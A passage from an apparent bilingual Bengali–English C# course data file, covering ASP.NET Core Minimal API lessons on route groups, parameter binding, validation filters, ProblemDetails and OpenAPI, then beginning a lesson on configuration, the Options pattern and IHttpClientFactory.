// Extension method keeps Program.cs clean!
public static class OrderEndpoints
{
    public static RouteGroupBuilder MapOrderEndpoints(this IEndpointRouteBuilder app)
    {
        var group = app.MapGroup("/api/v1/orders")
            .WithTags("Orders");

        group.MapGet("/{id:int:min(1)}", GetById)
            .WithName("GetOrderById");

        return group;
    }

    public static Results<Ok<OrderDto>, NotFound> GetById(int id)
        => id == 42
            ? TypedResults.Ok(new OrderDto(42, 199.50m))
            : TypedResults.NotFound();
}

public sealed record OrderDto(int Id, decimal Total);`,
          output: `GET /api/v1/orders/42  -> 200 OK {"id":42,"total":199.50}
GET /api/v1/orders/99  -> 404 Not Found
GET /api/v1/orders/abc -> 404 Not Found (rejected at routing)`,
          breakdown: [
            {
              bn: "`MapOrderEndpoints` এক্সটেনশন মেথডের ফলে `Program.cs`-এ শুধু `app.MapOrderEndpoints();` এক লাইন রাখলেই চলে।",
              en: "Feature extension methods keep `Program.cs` concise even when an API grows to 100+ endpoints.",
            },
            {
              bn: "`GetById` একটি সাধারণ স্ট্যাটিক মেথড হওয়ায় ইউনিট টেস্টে সরাসরি `OrderEndpoints.GetById(42)` কল করে `Assert.IsType<Ok<OrderDto>>(res.Result)` করা যায়!",
              en: "Because `GetById` is a plain static method returning `Results<Ok<OrderDto>, NotFound>`, unit testing needs zero HTTP mocking.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ২: Parameter Binding নিয়ম ও `[AsParameters]` দিয়ে ক্লিন সিগনেচার",
            en: "Step 2: Explicit Parameter Binding & Grouping With `[AsParameters]`",
          },
          explain: {
            bn: "Minimal API-তে প্রিমিটিভ টাইপ (`int`, `string`) বাইন্ড হয় Route/Query থেকে, কমপ্লেক্স টাইপ (`record`) বাইন্ড হয় JSON Body থেকে, আর DI-তে রেজিস্টার্ড টাইপ আসে Service Container থেকে। অনেক প্যারামিটার হলে `[AsParameters]` ব্যবহার করো!",
            en: "Primitives bind from route/query, complex types bind from the JSON body (on non-GET requests), and registered types resolve from DI. Group related inputs cleanly with `[AsParameters]`.",
          },
          lang: "csharp",
          code: `using Microsoft.AspNetCore.Mvc;

public sealed record SearchCatalogRequest(
    [property: FromRoute] string Category,
    [property: FromQuery] string? Term,
    [property: FromQuery] int Page = 1,
    [property: FromHeader(Name = "X-Correlation-Id")] string? CorrelationId = null);

// Handler stays ultra-readable even with 4 input sources:
// app.MapGet("/api/v1/catalog/{category}", SearchHandler);
static string SearchHandler([AsParameters] SearchCatalogRequest req)
    => $"Category={req.Category}, Term={req.Term ?? "*"}, Page={req.Page}, Corr={req.CorrelationId ?? "none"}";

var sample = new SearchCatalogRequest("books", "dotnet", 2, "req-901");
Console.WriteLine(SearchHandler(sample));`,
          output: `Category=books, Term=dotnet, Page=2, Corr=req-901`,
          breakdown: [
            {
              bn: "স্পষ্ট `[FromRoute]`, `[FromQuery]`, `[FromHeader]` অ্যাট্রিবিউট কোডের পাঠযোগ্যতা বাড়ায় এবং ভুল বাইন্ডিং সোর্স এড়ায়।",
              en: "Explicit binding attributes document the HTTP contract and prevent accidental mis-binding.",
            },
            {
              bn: "DI সার্ভিসও (যেমন `ILogger<T>` বা `CancellationToken`) `[AsParameters]` টাইপের ভেতরে প্রপার্টি হিসেবে রাখা যায়।",
              en: "Even DI services and `CancellationToken` can live inside an `[AsParameters]` container.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ৩: Endpoint Filter দিয়ে পুনর্ব্যবহারযোগ্য Validation ও `ValidationProblem`",
            en: "Step 3: Reusable Validation via `IEndpointFilter` & `ValidationProblem`",
          },
          explain: {
            bn: "হ্যান্ডলারের ভেতরে ভ্যালিডেশন `if`-চেকের জঙ্গল না বানিয়ে একটি `IEndpointFilter` বানাও যা অবৈধ ইনপুটে হ্যান্ডলারকে না চালিয়েই RFC 9457 `ValidationProblem` (HTTP 400) রিটার্ন করে।",
            en: "Move repetitive input validation into an `IEndpointFilter` that short-circuits invalid requests with a standardized `400 ValidationProblem`.",
          },
          lang: "csharp",
          code: `using Microsoft.AspNetCore.Http.HttpResults;

public sealed record CreateCoupon(string Code, int DiscountPercent);

public sealed class CouponValidatorFilter : IEndpointFilter
{
    public async ValueTask<object?> InvokeAsync(
        EndpointFilterInvocationContext ctx,
        EndpointFilterDelegate next)
    {
        var dto = ctx.GetArgument<CreateCoupon>(0);
        var errors = new Dictionary<string, string[]>();

        if (string.IsNullOrWhiteSpace(dto.Code) || dto.Code.Length < 4)
            errors["code"] = ["Code must be at least 4 characters."];
        if (dto.DiscountPercent is < 1 or > 80)
            errors["discountPercent"] = ["Discount must be between 1 and 80."];

        if (errors.Count > 0)
            return TypedResults.ValidationProblem(errors);

        return await next(ctx); // Proceed to the endpoint handler
    }
}

// Attach with: group.MapPost("/coupons", CreateHandler).AddEndpointFilter<CouponValidatorFilter>();`,
          output: `HTTP/1.1 400 Bad Request
Content-Type: application/problem+json
{
  "type": "https://tools.ietf.org/html/rfc9110#section-15.5.1",
  "title": "One or more validation errors occurred.",
  "status": 400,
  "errors": {
    "code": ["Code must be at least 4 characters."],
    "discountPercent": ["Discount must be between 1 and 80."]
  }
}`,
          breakdown: [
            {
              bn: "ফিল্টারের ভেতরে `await next(ctx)` কল না করে সরাসরি `TypedResults.ValidationProblem(errors)` রিটার্ন করলে পাইপলাইন শর্ট-সার্কিট হয় — হ্যান্ডলার রান হয় না।",
              en: "Returning `TypedResults.ValidationProblem(errors)` without calling `await next(ctx)` cleanly short-circuits the endpoint.",
            },
            {
              bn: "ফিল্টারের `await next(ctx)`-এর পরে রেজাল্ট ইন্সপেক্ট বা লগ করাও সম্ভব — ঠিক মিডলওয়্যারের মতো, তবে এন্ডপয়েন্ট-স্কোপড।",
              en: "Code after `await next(ctx)` can inspect or log the handler's return object on the way out.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ৪: RFC 9457 `ProblemDetails` ও .NET 9 `AddOpenApi` / `MapOpenApi`",
            en: "Step 4: Enabling Global `ProblemDetails` & Native .NET 9 OpenAPI",
          },
          explain: {
            bn: "`AddProblemDetails()` কাস্টমাইজ করে প্রতিটি এররে `traceId` যোগ করো এবং `AddOpenApi()`/`MapOpenApi()` দিয়ে আধুনিক OpenAPI v3 ডকুমেন্ট প্রকাশ করো।",
            en: "Customize `AddProblemDetails()` to enrich every error response with a `traceId`, and expose live OpenAPI metadata with `AddOpenApi()` and `MapOpenApi()`.",
          },
          lang: "csharp",
          code: `using System.Diagnostics;

// In Program.cs:
builder.Services.AddProblemDetails(options =>
{
    options.CustomizeProblemDetails = ctx =>
    {
        ctx.ProblemDetails.Extensions["traceId"] =
            Activity.Current?.Id ?? ctx.HttpContext.TraceIdentifier;
    };
});

builder.Services.AddOpenApi("v1", options =>
{
    options.AddDocumentTransformer((doc, _, _) =>
    {
        doc.Info.Title = "Bookstore Minimal API";
        doc.Info.Version = "v1";
        return Task.CompletedTask;
    });
});

// Middleware pipeline:
app.UseExceptionHandler();   // Turns unhandled exceptions into 500 ProblemDetails
app.UseStatusCodePages();    // Turns empty 404/405 responses into ProblemDetails

if (app.Environment.IsDevelopment())
{
    app.MapOpenApi();        // Exposes GET /openapi/v1.json
}`,
          output: `GET /openapi/v1.json -> 200 OK (OpenAPI 3.0 JSON with BookDto & ValidationProblem schemas)
GET /api/v1/unknown  -> 404 Not Found (application/problem+json with traceId)`,
          breakdown: [
            {
              bn: "`CustomizeProblemDetails` দিয়ে `traceId` যোগ করলে সাপোর্ট টিম ইউজারের স্ক্রিনশট দেখেই সার্ভার লগ খুঁজে বের করতে পারে।",
              en: "Attaching `traceId` to every `ProblemDetails` payload lets operators correlate client error reports straight to distributed traces.",
            },
            {
              bn: "`AddDocumentTransformer` দিয়ে OpenAPI ডকুমেন্টের শিরোনাম, ভার্সন বা JWT সিকিউরিটি স্কিম প্রোগ্রাম্যাটিকভাবে যুক্ত করা যায়।",
              en: "`AddDocumentTransformer` lets you enrich OpenAPI metadata (title, version, bearer auth scheme) without third-party reflection packages.",
            },
          ],
        },
      ],
      symbolWarning: {
        title: {
          bn: "Minimal APIs বনাম MVC Controllers ও মূল API চিটশিট",
          en: "Minimal APIs vs. MVC Controllers & Key Primitives Cheat Sheet",
        },
        items: [
          {
            symbol: "MapGroup(\"/api/v1/...\")",
            context: { bn: "রুট অর্গানাইজেশন", en: "Route organization" },
            meaning: {
              bn: "একগুচ্ছ এন্ডপয়েন্টে শেয়ার্ড প্রিফিক্স, ট্যাগ, অথরাইজেশন ও ফিল্টার প্রয়োগ করে।",
              en: "Applies shared URL prefixes, OpenAPI tags, auth policies, and filters to a group of endpoints.",
            },
          },
          {
            symbol: "TypedResults.Ok / NotFound",
            context: { bn: "হ্যান্ডলার রিটার্ন ভ্যালু", en: "Handler return values" },
            meaning: {
              bn: "কংক্রিট `IResult` সাবটাইপ রিটার্ন করে — ইউনিট-টেস্টযোগ্য ও OpenAPI-বান্ধব।",
              en: "Returns concrete `IResult` subtypes that are directly testable and auto-document OpenAPI schemas.",
            },
          },
          {
            symbol: "[AsParameters]",
            context: { bn: "প্যারামিটার বাইন্ডিং", en: "Parameter binding" },
            meaning: {
              bn: "একাধিক Route/Query/Header/DI প্যারামিটারকে একটি রেকর্ড বা স্ট্রাক্টে গুছিয়ে নেয়।",
              en: "Bundles route, query, header, and DI arguments into a single clean parameter object.",
            },
          },
          {
            symbol: "AddOpenApi() / MapOpenApi()",
            context: { bn: ".NET 9 বিল্ট-ইন OpenAPI", en: ".NET 9 built-in OpenAPI" },
            meaning: {
              bn: "এন্ডপয়েন্ট মেটাডেটা থেকে নেটিভ `/openapi/v1.json` ডকুমেন্ট তৈরি ও সার্ভ করে।",
              en: "Generates and serves native `/openapi/v1.json` specifications directly from ASP.NET Core endpoint metadata.",
            },
          },
        ],
      },
      expressionInspector: [
        {
          expr: "Results<Ok<BookDto>, NotFound>",
          type: "struct Results<T1, T2> : IResult, IEndpointMetadataProvider",
          value: "Compile-time union of HTTP 200 and HTTP 404",
          explanation: {
            bn: "হ্যান্ডলার শুধু `Ok<BookDto>` বা `NotFound` রিটার্ন করতে পারবে — অন্য কোনো টাইপ রিটার্ন করতে চাইলে কম্পাইলারই এরর দেবে!",
            en: "Enforces at compile time that the handler can only return 200 `Ok<BookDto>` or 404 `NotFound`, while feeding both into OpenAPI.",
          },
        },
        {
          expr: "app.MapGet(\"/items/{id:int:min(1)}\", handler)",
          type: "RouteHandlerBuilder",
          value: "Matches /items/1..N; rejects /items/0 with 404",
          explanation: {
            bn: "দুটি চেইনড রাউট কনস্ট্রেইন্ট (`int` এবং `min(1)`) — শর্ত না মিললে হ্যান্ডলার কল না করেই 404 দেয়।",
            en: "Chained route constraints ensure non-numeric or non-positive IDs never match this endpoint.",
          },
        },
        {
          expr: "TypedResults.ValidationProblem(errors)",
          type: "ValidationProblem (HTTP 400)",
          value: "Content-Type: application/problem+json",
          explanation: {
            bn: "ফিল্ড-ভিত্তিক ভ্যালিডেশন এরর ডিকশনারি নিয়ে স্ট্যান্ডার্ড RFC 9457 400 রেসপন্স তৈরি করে।",
            en: "Produces an RFC 9457 `HttpValidationProblemDetails` payload with per-field error arrays.",
          },
        },
        {
          expr: "builder.Services.AddProblemDetails()",
          type: "IServiceCollection",
          value: "Registers DefaultProblemDetailsWriter",
          explanation: {
            bn: "`UseExceptionHandler()` ও `UseStatusCodePages()`-কে স্ট্যান্ডার্ড JSON এরর লিখতে সক্ষম করে।",
            en: "Enables ASP.NET Core error middleware to emit consistent RFC 9457 JSON across all error codes.",
          },
        },
      ],
      walkthroughTitle: {
        bn: "Minimal APIs-এর ৩টি বাস্তবসম্মত ফাঁদ ও সমাধান",
        en: "3 Real-World Minimal API Traps & How to Fix Them",
      },
      traps: [
        {
          title: {
            bn: "Trap 1: `MapGet` হ্যান্ডলারে কমপ্লেক্স রেকর্ড প্যারামিটার দিয়ে স্টার্টআপ ক্র্যাশ",
            en: "Trap 1: Binding a Complex Record Directly in `MapGet` Without `[AsParameters]`",
          },
          severity: "crash",
          lang: "csharp",
          incorrectCode: `public sealed record FilterDto(string? Category, int Page);

// BUG: Minimal API assumes complex types come from HTTP Body,
// but GET requests cannot bind a body by default!
app.MapGet("/api/books", (FilterDto filter) => TypedResults.Ok(filter));`,
          errorOutput: `System.InvalidOperationException: Body was inferred but the method does not allow inferred body parameters.
Below is the list of parameters that we found:
Parameter           | Source
filter              | Body (Inferred)`,
          correctCode: `public sealed record FilterDto(string? Category, int Page = 1);

// FIX: Use [AsParameters] so properties bind from query string (?category=cs&page=2)
app.MapGet("/api/books", ([AsParameters] FilterDto filter) => TypedResults.Ok(filter));`,
          explanation: {
            bn: "Minimal API বাই-ডিফল্ট যেকোনো কমপ্লেক্স ক্লাস/রেকর্ডকে JSON Body হিসেবে ধরে নেয় — কিন্তু HTTP `GET`-এ Body বাইন্ডিং নিষিদ্ধ! কুয়েরি স্ট্রিং থেকে বাইন্ড করতে `[AsParameters]` দাও (অথবা বডি পাঠাতে `MapPost` ব্যবহার করো)।",
            en: "Minimal APIs infer JSON body binding for non-primitive types, which throws at startup on `MapGet`. Add `[AsParameters]` to bind properties from the query string/route instead.",
          },
        },
        {
          title: {
            bn: "Trap 2: `Results.Ok` ব্যবহার করায় OpenAPI ডকুমেন্টেশন ও ইউনিট টেস্ট ভেঙে যাওয়া",
            en: "Trap 2: Returning Untyped `IResult` (`Results.Ok`) Starves OpenAPI Metadata",
          },
          severity: "compile-error",
          lang: "csharp",
          incorrectCode: `// Untyped IResult hides 200 BookDto and 404 NotFound from OpenAPI & tests
app.MapGet("/books/{id:int}", IResult (int id) =>
    id == 1 ? Results.Ok(new BookDto(1, "C#")) : Results.NotFound());

// In unit tests: you cannot assert result is Ok<BookDto> cleanly without internal types!`,
          errorOutput: `OpenAPI /openapi/v1.json output:
"responses": { "200": { "description": "OK" } }   // Missing BookDto schema and 404 response!`,
          correctCode: `// Strongly-typed union populates OpenAPI (200 BookDto + 404) automatically
app.MapGet("/books/{id:int}", Results<Ok<BookDto>, NotFound> (int id) =>
    id == 1 ? TypedResults.Ok(new BookDto(1, "C#")) : TypedResults.NotFound());`,
          explanation: {
            bn: "`Results.Ok(...)` রিটার্ন করলে রিটার্ন টাইপ হয় `IResult`, তাই OpenAPI জানে না কোন স্ট্যাটাস কোড বা কোন DTO আসবে। `Results<Ok<BookDto>, NotFound>` + `TypedResults` ব্যবহার করলে ডকুমেন্টেশন ও কম্পাইলার সবসময় সিঙ্কে থাকে।",
            en: "Untyped `IResult` hides both response schemas and status codes from `MapOpenApi()`. Returning `Results<T1, T2>` with `TypedResults` keeps code, tests, and OpenAPI permanently in sync.",
          },
        },
        {
          title: {
            bn: "Trap 3: `AddProblemDetails()` ছাড়া প্রোডাকশনে অসঙ্গত বা ফাঁকা ৫০০ এরর",
            en: "Trap 3: Forgetting `AddProblemDetails()` + `UseExceptionHandler()`",
          },
          severity: "security",
          lang: "csharp",
          incorrectCode: `var builder = WebApplication.CreateBuilder(args);
var app = builder.Build();

// No AddProblemDetails() and no UseExceptionHandler()!
// In Development: leaks full stack traces & file paths.
// In Production: returns empty 500 body with no traceId or JSON structure.
app.MapGet("/boom", () => { throw new InvalidOperationException("DB password sync failed"); });`,
          errorOutput: `HTTP/1.1 500 Internal Server Error
Content-Length: 0   (in Production - breaks JSON clients!)`,
          correctCode: `var builder = WebApplication.CreateBuilder(args);
builder.Services.AddProblemDetails();

var app = builder.Build();
app.UseExceptionHandler(); // Safely hides internal exception details in Production
app.UseStatusCodePages();  // Formats 404/405 as RFC 9457 ProblemDetails`,
          explanation: {
            bn: "`UseExceptionHandler()` ও `AddProblemDetails()` না থাকলে প্রোডাকশনে আনহ্যান্ডেলড এক্সেপশনে ফাঁকা ৫০০ আসে (বা ভুল করে Developer Exception Page চালু থাকলে ইন্টারনাল স্ট্যাক ট্রেস লিক হয়)।",
            en: "Always pair `AddProblemDetails()` with `UseExceptionHandler()` and `UseStatusCodePages()` so internal exceptions never leak sensitive details while clients still receive valid RFC 9457 JSON.",
          },
        },
      ],
      advancedDive: {
        heading: {
          bn: "Minimal APIs বনাম MVC Controllers এবং Native AOT প্রস্তুত রাখা",
          en: "Choosing Minimal APIs vs. MVC Controllers & Native AOT Readiness",
        },
        intro: {
          bn: "সিনিয়র ইঞ্জিনিয়াররা অন্ধভাবে একটির পেছনে ছোটে না — কখন Minimal API আর কখন MVC Controller বেছে নিতে হবে তা স্পষ্টভাবে জানে।",
          en: "Senior .NET engineers pick between Minimal APIs and MVC Controllers based on workload constraints rather than hype.",
        },
        blocks: [
          {
            title: {
              bn: "১. Minimal APIs বনাম MVC Controllers — প্র্যাকটিক্যাল তুলনা",
              en: "1. Minimal APIs vs. MVC Controllers — Practical Comparison",
            },
            body: {
              bn: "Minimal APIs তৈরি হয়েছে .NET 8/9-এর **Request Delegate Generator (RDG)** ও **Native AOT** সাপোর্ট মাথায় রেখে — স্টার্টআপ ফাস্ট, মেমোরি কম এবং ল্যাম্বডা/স্ট্যাটিক মেথড খুব সরাসরি। অন্যদিকে তোমার অ্যাপে যদি **Razor Views**, **OData**, ভারী **JSON Patch** বা ডজনখানেক লিগ্যাসি MVC `ActionFilter` থাকে, তবে MVC Controllers এখনো পুরোপুরি সাপোর্টেড এবং চমৎকার পছন্দ।",
              en: "Minimal APIs support source-generated request delegates and Native AOT with lower memory footprint and faster cold starts. MVC Controllers remain the right choice when you rely on Razor Views, OData, `JsonPatchDocument`, or existing `ActionFilter`/`ModelBinder` ecosystems.",
            },
          },
          {
            title: {
              bn: "২. JSON Source Generation (`JsonSerializerContext`) দিয়ে রিফ্লেকশন শূন্য করা",
              en: "2. Eliminating Reflection With System.Text.Json Source Generation",
            },
            body: {
              bn: "হাই-থ্রুপুট Minimal API-তে `ConfigureHttpJsonOptions` দিয়ে সোর্স-জেনারেটেড `JsonSerializerContext` যুক্ত করলে রানটাইম রিফ্লেকশন বন্ধ হয় এবং ক্লাউড কন্টেইনারে কোল্ড-স্টার্ট অনেক দ্রুত হয়।",
              en: "Registering a `[JsonSerializable]` context via `ConfigureHttpJsonOptions` removes runtime reflection from JSON serialization and unlocks Native AOT deployment.",
            },
            lang: "csharp",
            code: `using System.Text.Json.Serialization;

[JsonSerializable(typeof(BookDto))]
[JsonSerializable(typeof(IReadOnlyList<BookDto>))]
internal partial class AppJsonContext : JsonSerializerContext { }

// In Program.cs:
builder.Services.ConfigureHttpJsonOptions(options =>
{
    options.SerializerOptions.TypeInfoResolverChain.Insert(0, AppJsonContext.Default);
});`,
          },
        ],
        checklist: [
          {
            bn: "প্রতিটি রিসোর্সকে আলাদা `MapGroup(\"/api/v1/...\")` এক্সটেনশন মেথডে সাজাও।",
            en: "Organize endpoints into feature-based `MapGroup(\"/api/v1/...\")` extension methods.",
          },
          {
            bn: "সব হ্যান্ডলারে `Results<Ok<T>, ...>` + `TypedResults` ব্যবহার করো।",
            en: "Return `Results<T1, T2>` unions via `TypedResults` for testability and OpenAPI accuracy.",
          },
          {
            bn: "`AddProblemDetails()`, `UseExceptionHandler()`, ও `UseStatusCodePages()` চালু রাখো।",
            en: "Enable `AddProblemDetails()`, `UseExceptionHandler()`, and `UseStatusCodePages()` globally.",
          },
          {
            bn: "ইনপুট ভ্যালিডেশন `IEndpointFilter`-এ সরিয়ে `TypedResults.ValidationProblem` রিটার্ন করো।",
            en: "Keep input validation in reusable `IEndpointFilter` implementations returning `ValidationProblem`.",
          },
        ],
      },
      practicePrompt: {
        title: {
          bn: "মিনি চ্যালেঞ্জ: `Notes` Minimal API গ্রুপ তৈরি করো (GET + POST + Filter)",
          en: "Mini Challenge: Build a `Notes` Minimal API Group (GET + POST + Filter)",
        },
        prompt: {
          bn: "`/api/v1/notes` গ্রুপে দুটি এন্ডপয়েন্ট লেখো: ১) `GET /{id:int:min(1)}` যা `Results<Ok<NoteDto>, NotFound>` রিটার্ন করবে, ২) `POST /` যা `CreateNote(string Text)` নিয়ে একটি Endpoint Filter দিয়ে চেক করবে `Text` যেন খালি না হয় এবং সর্বোচ্চ ২০০ অক্ষর হয় (ভুল হলে `TypedResults.ValidationProblem`)।",
          en: "Create a `/api/v1/notes` route group with: (1) `GET /{id:int:min(1)}` returning `Results<Ok<NoteDto>, NotFound>`, and (2) `POST /` taking `CreateNote(string Text)` protected by an `IEndpointFilter` that rejects blank or >200-char text with `TypedResults.ValidationProblem`.",
        },
        hint: {
          bn: "একটি `NoteDto(int Id, string Text)` রেকর্ড, `ValidateNoteFilter : IEndpointFilter`, এবং `TypedResults.Created` ব্যবহার করো।",
          en: "Define `NoteDto(int Id, string Text)`, implement `ValidateNoteFilter : IEndpointFilter`, and return `TypedResults.Created($\"/api/v1/notes/{id}\", note)`.",
        },
        lang: "csharp",
        sampleSolution: `using System.Collections.Concurrent;
using Microsoft.AspNetCore.Http.HttpResults;

public sealed record NoteDto(int Id, string Text);
public sealed record CreateNote(string Text);

public sealed class ValidateNoteFilter : IEndpointFilter
{
    public async ValueTask<object?> InvokeAsync(
        EndpointFilterInvocationContext context,
        EndpointFilterDelegate next)
    {
        var input = context.GetArgument<CreateNote>(0);
        var errors = new Dictionary<string, string[]>();

        if (string.IsNullOrWhiteSpace(input.Text))
            errors["text"] = ["Note text is required."];
        else if (input.Text.Length > 200)
            errors["text"] = ["Note text must be 200 characters or fewer."];

        return errors.Count > 0
            ? TypedResults.ValidationProblem(errors)
            : await next(context);
    }
}

public static class NotesEndpoints
{
    private static int _seq;
    private static readonly ConcurrentDictionary<int, NoteDto> Store = new();

    public static RouteGroupBuilder MapNotes(this IEndpointRouteBuilder app)
    {
        var group = app.MapGroup("/api/v1/notes").WithTags("Notes");

        group.MapGet("/{id:int:min(1)}", Results<Ok<NoteDto>, NotFound> (int id) =>
            Store.TryGetValue(id, out var note)
                ? TypedResults.Ok(note)
                : TypedResults.NotFound());

        group.MapPost("/", Results<Created<NoteDto>, ValidationProblem> (CreateNote input) =>
        {
            int id = Interlocked.Increment(ref _seq);
            var note = new NoteDto(id, input.Text.Trim());
            Store[id] = note;
            return TypedResults.Created($"/api/v1/notes/{id}", note);
        }).AddEndpointFilter<ValidateNoteFilter>();

        return group;
    }
}`,
      },
      nextBridge: {
        text: {
          bn: "তোমার Minimal API এখন ক্লিন, ভ্যালিডেটেড এবং OpenAPI-ডকুমেন্টেড! **কিন্তু এই API-র API Key, টাইমআউট সেটিংস কোথা থেকে নিরাপদে পড়বে, আর অন্য মাইক্রোসার্ভিসে HTTP কল পাঠাতে `new HttpClient()` করলে কেন সার্ভারের TCP পোর্ট ফুরিয়ে ক্র্যাশ করে?** চলো পরের অধ্যায়ে শিখি Configuration, Options Pattern এবং `IHttpClientFactory`!",
          en: "Your Minimal API is now clean, validated, and OpenAPI-documented! **Next question: how do you safely load secrets/settings with startup validation, and why does `using var client = new HttpClient()` exhaust TCP ports in production?** Let's master Configuration, the Options Pattern, and `IHttpClientFactory`!",
        },
        nextSlug: "dotnet-config-options-httpclient",
        nextTitle: {
          bn: "Configuration, Options Pattern ও IHttpClientFactory",
          en: "Configuration, Options Pattern & IHttpClientFactory",
        },
      },
    },
  },

  // =========================================================================
  // LESSON 20: Layered Configuration, Options Pattern & IHttpClientFactory
  // =========================================================================
  {
    slug: "dotnet-config-options-httpclient",
    stageId: 1,
    order: 20,
    csharpCurriculumTier: 3,
    codeMode: "csharp-only",
    title: {
      bn: "Layered Configuration, Options Pattern ও IHttpClientFactory (Socket Exhaustion ও DNS)",
      en: "Layered Configuration, Options Pattern & IHttpClientFactory (Socket Exhaustion & DNS)",
    },
    shortTitle: {
      bn: "Options & HttpClientFactory",
      en: "Options & HttpClientFactory",
    },
    summary: {
      bn: "`appsettings.json` -> Environment Variables -> User Secrets স্তরবিন্যাস, **`IOptions<T>` বনাম `IOptionsSnapshot<T>` বনাম `IOptionsMonitor<T>`**, `ValidateDataAnnotations().ValidateOnStart()`, এবং **`IHttpClientFactory` / Typed Clients** কেন TCP `TIME_WAIT` সকেট নিঃশেষ ও Singleton DNS স্টেলনেস দুটোই সমাধান করে তা শেখো।",
      en: "Master layered configuration (`appsettings.json`, env vars, User Secrets), `IOptions<T>` vs. `IOptionsSnapshot<T>` vs. `IOptionsMonitor<T>`, fail-fast `ValidateDataAnnotations().ValidateOnStart()`, and how `IHttpClientFactory` / Typed Clients solve both TCP `TIME_WAIT` socket exhaustion and stale DNS caching.",
    },
    readMinutes: 18,
    difficulty: "Intermediate",
    prerequisites: ["dotnet-minimal-apis-openapi"],
    whyItMatters: {
      bn: "প্রোডাকশন .NET আউটেজের দুটি সবচেয়ে বিখ্যাত কারণ হলো: ১) ভুল কনফিগারেশন বা অনুপস্থিত API Key যা স্টার্টআপে না ধরে রাত ৩টায় ইউজারের রিকোয়েস্টে ক্র্যাশ করে, এবং ২) হট পাথে `using var client = new HttpClient()` লিখে সার্ভারের সব TCP পোর্ট `TIME_WAIT`-এ আটকে দেওয়া (অথবা উল্টোদিকে স্ট্যাটিক `HttpClient` দিয়ে DNS ফেইলওভার মিস করা)। এই অধ্যায় তোমাকে দুটো বিপর্যয় থেকেই স্থায়ীভাবে বাঁচাবে!",
      en: "Two of the most infamous .NET production outages are (1) missing or invalid config keys that only explode at 3 AM when a user hits an endpoint, and (2) `using var client = new HttpClient()` exhausting ephemeral TCP ports in `TIME_WAIT` (or the opposite trap: a bare singleton `HttpClient` ignoring DNS rotations). Mastering Options + `IHttpClientFactory` eliminates both permanently.",
    },
    mentalModel: {
      heading: {
        bn: "কনফিগারেশন হলো স্তরের পর স্তর ওভাররাইড, আর `IHttpClientFactory` হলো DNS-সচেতন কানেকশন পুল ম্যানেজার",
        en: "Configuration Is a Priority Stack; `IHttpClientFactory` Is a DNS-Aware Connection Pool Manager",
      },
      paragraphs: [
        {
          bn: "ASP.NET Core-এ `WebApplication.CreateBuilder(args)` স্বয়ংক্রিয়ভাবে একটি **Layered Configuration** স্ট্যাক তৈরি করে: প্রথমে `appsettings.json`, তার ওপর `appsettings.{Environment}.json`, ডেভেলপমেন্টে **User Secrets** (যা গিট রিপোর বাইরে থাকে), তার ওপর **Environment Variables** (`Payment__ApiKey` -> `Payment:ApiKey`), এবং সবার ওপরে কমান্ড-লাইন আর্গুমেন্ট। পরের স্তর আগের স্তরকে ওভাররাইড করে — তাই এক ইমেজ বানিয়েই Dev, Staging, Production-এ শুধু এনভায়রনমেন্ট ভ্যারিয়েবল বদলে চালানো যায়!",
          en: "`WebApplication.CreateBuilder(args)` automatically wires a **layered configuration stack**: `appsettings.json` -> `appsettings.{Environment}.json` -> **User Secrets** (Development only, outside Git) -> **Environment Variables** (where `__` maps to `:`, e.g., `Payment__ApiKey`) -> Command-line args. Later layers override earlier ones, enabling immutable container deployments across Dev, Staging, and Production.",
        },
        {
          bn: "কনফিগারেশন সরাসরি `IConfiguration[\"Payment:Timeout\"]` দিয়ে স্ট্রিং হিসেবে না পড়ে **Options Pattern** ব্যবহার করো। এতে তিনটি ইন্টারফেস আছে এবং তাদের লাইফটাইম বোঝা অপরিহার্য: **`IOptions<T>`** (Singleton — স্টার্টআপে একবার পড়ে, লাইভ রিলোড করে না), **`IOptionsSnapshot<T>`** (Scoped — প্রতিটি HTTP রিকোয়েস্টে নতুন মান পড়ে, কিন্তু Singleton সার্ভিসে ইনজেক্ট করা যায় না!), এবং **`IOptionsMonitor<T>`** (Singleton — `.CurrentValue` দিয়ে সবসময় তাজা মান দেয় এবং `OnChange` ইভেন্ট শোনায়)। সাথে `.ValidateDataAnnotations().ValidateOnStart()` যোগ করলে ভুল কনফিগারেশনে অ্যাপ বুট হওয়ার সাথে সাথেই ক্র্যাশ করে জানান দেবে।",
          en: "Never sprinkle raw magic strings like `config[\"Payment:Timeout\"]` across services. Bind a strongly-typed class via the **Options Pattern**: **`IOptions<T>`** (Singleton, read once at startup), **`IOptionsSnapshot<T>`** (Scoped, recomputed per request—never inject into Singletons!), and **`IOptionsMonitor<T>`** (Singleton, live `.CurrentValue` + `OnChange` callbacks). Chain `.ValidateDataAnnotations().ValidateOnStart()` so misconfiguration fails fast at startup.",
        },
        {
          bn: "এবার .NET-এর সবচেয়ে বড় নেটওয়ার্কিং রহস্য: **`HttpClient` আসলে `IDisposable` হলেও একে প্রতি রিকোয়েস্টে `using var client = new HttpClient()` করা মারাত্মক ভুল!** কারণ `Dispose()` করার সাথে সাথে নিচের TCP কানেকশন বন্ধ হয়ে OS কার্নেলে **৬০–২৪০ সেকেন্ডের জন্য `TIME_WAIT`** অবস্থায় আটকে থাকে। প্রতি সেকেন্ডে শত শত কল করলে মেশিনের সব ephemeral পোর্ট ফুরিয়ে `SocketException` আসে! আবার ঠিক উল্টো কাজ করে একটি `static readonly HttpClient` রাখলে আরেক বিপদ: সেটি একবার পাওয়া IP অ্যাড্রেস চিরকাল ধরে রাখে, ফলে ক্লাউডে DNS আপডেট হলে মৃত IP-তে কল যেতেই থাকে। **`IHttpClientFactory` ও Typed Clients** দুটি সমস্যাই সমাধান করে: এরা হালকা `HttpClient` বানায় কিন্তু নিচের `HttpMessageHandler` পুল করে রাখে এবং প্রতি ২ মিনিটে (ডিফল্ট) রোটেট করে তাজা DNS রিসলভ করে!",
          en: "Now the famous .NET networking paradox: although `HttpClient` implements `IDisposable`, wrapping `using var client = new HttpClient()` per request is a disaster. Disposing closes the underlying TCP socket, leaving it stuck in OS **`TIME_WAIT`** for 60–240 seconds; under load, ephemeral ports run out (`SocketException`). Yet the naive fix—a single `static readonly HttpClient`—causes a second outage: pooled connections stay open forever and **ignore DNS changes** during blue-green deploys or failovers. **`IHttpClientFactory` (and Typed Clients)** solves both by pooling the underlying `HttpMessageHandler` instances and rotating them periodically (default 2 minutes) to pick up fresh DNS records!",
        },
      ],
      analogy: {
